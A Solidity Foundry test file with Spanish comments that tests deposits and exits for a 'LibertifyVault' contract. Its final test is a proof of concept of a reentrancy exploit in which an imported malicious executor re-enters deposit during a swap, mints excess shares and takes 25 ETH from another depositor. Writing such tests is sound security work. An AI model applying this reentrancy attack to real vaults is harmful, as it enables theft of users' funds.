// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import {Test} from "forge-std/Test.sol";
import {LibertifyVault} from "../src/LibertifyVault.sol";
import {Router, EjecutorHonesto} from "./mocks/Router.sol";
import {EjecutorMalicioso} from "./attackers/EjecutorMalicioso.sol";

/// Tests minimalistas y pavos, sin atacante: depositar y salir.
contract LibertifyVaultTest is Test {
    LibertifyVault vault;
    Router router;
    EjecutorHonesto honesto;

    address alice = makeAddr("alice");
    address bob = makeAddr("bob");

    function setUp() public {
        router = new Router();
        vault = new LibertifyVault(router);
        honesto = new EjecutorHonesto();
        vm.deal(alice, 100 ether);
        vm.deal(bob, 100 ether);
    }

    function test_PrimerDepositoRecibeUnaSharePorWei() public {
        vm.prank(alice);
        uint256 shares = vault.deposit{value: 100 ether}(address(honesto));

        assertEq(shares, 100 ether);
        assertEq(vault.totalSupply(), 100 ether);
        assertEq(address(vault).balance, 100 ether);
    }

    function test_SegundoDepositoRecibeSharesProporcionales() public {
        vm.prank(alice);
        vault.deposit{value: 100 ether}(address(honesto));
        vm.prank(bob);
        uint256 shares = vault.deposit{value: 50 ether}(address(honesto));

        // Bob agrega el 50 % de lo que había: recibe el 50 % de las shares que había.
        assertEq(shares, 50 ether);
    }

    function test_ExitDevuelveLoDepositado() public {
        vm.prank(alice);
        vault.deposit{value: 100 ether}(address(honesto));
        vm.prank(bob);
        vault.deposit{value: 50 ether}(address(honesto));

        vm.prank(bob);
        assertEq(vault.exit(), 50 ether);
        vm.prank(alice);
        assertEq(vault.exit(), 100 ether);

        assertEq(alice.balance, 100 ether);
        assertEq(bob.balance, 100 ether);
        assertEq(address(vault).balance, 0);
    }

    function test_RevierteSinValor() public {
        vm.prank(alice);
        vm.expectRevert(LibertifyVault.ZeroDeposit.selector);
        vault.deposit(address(honesto));
    }

    // ---------------------------------------------------------------------------------------
    // PoC: el ataque de Libertify, simplificado
    // ---------------------------------------------------------------------------------------

    /// Alice deposita 100. El atacante hace un depósito de 100 que, durante el swap y antes de
    /// devolver su resultado, dispara otro de 100. El de afuera divide la `totalSupply` nueva
    /// (200) por la foto vieja de `nav` (100) y recibe 200 shares en lugar de 100.
    function test_Exploit_ReentradaAcunaSharesDeMas() public {
        vm.prank(alice);
        vault.deposit{value: 100 ether}(address(honesto));

        EjecutorMalicioso atacante = new EjecutorMalicioso{value: 200 ether}(vault);
        atacante.atacar(100 ether, 100 ether);

        // El atacante puso 200 y se llevó 225: los 25 de más son de Alice.
        assertEq(address(atacante).balance, 225 ether, "el atacante gana 25 ETH");

        // A Alice le quedan 100 shares de las 100 que hay, pero el vault tiene solo 75 ETH.
        vm.prank(alice);
        uint256 recupera = vault.exit();
        assertEq(recupera, 75 ether, "Alice pierde 25 ETH");
        assertEq(address(vault).balance, 0);
    }
}
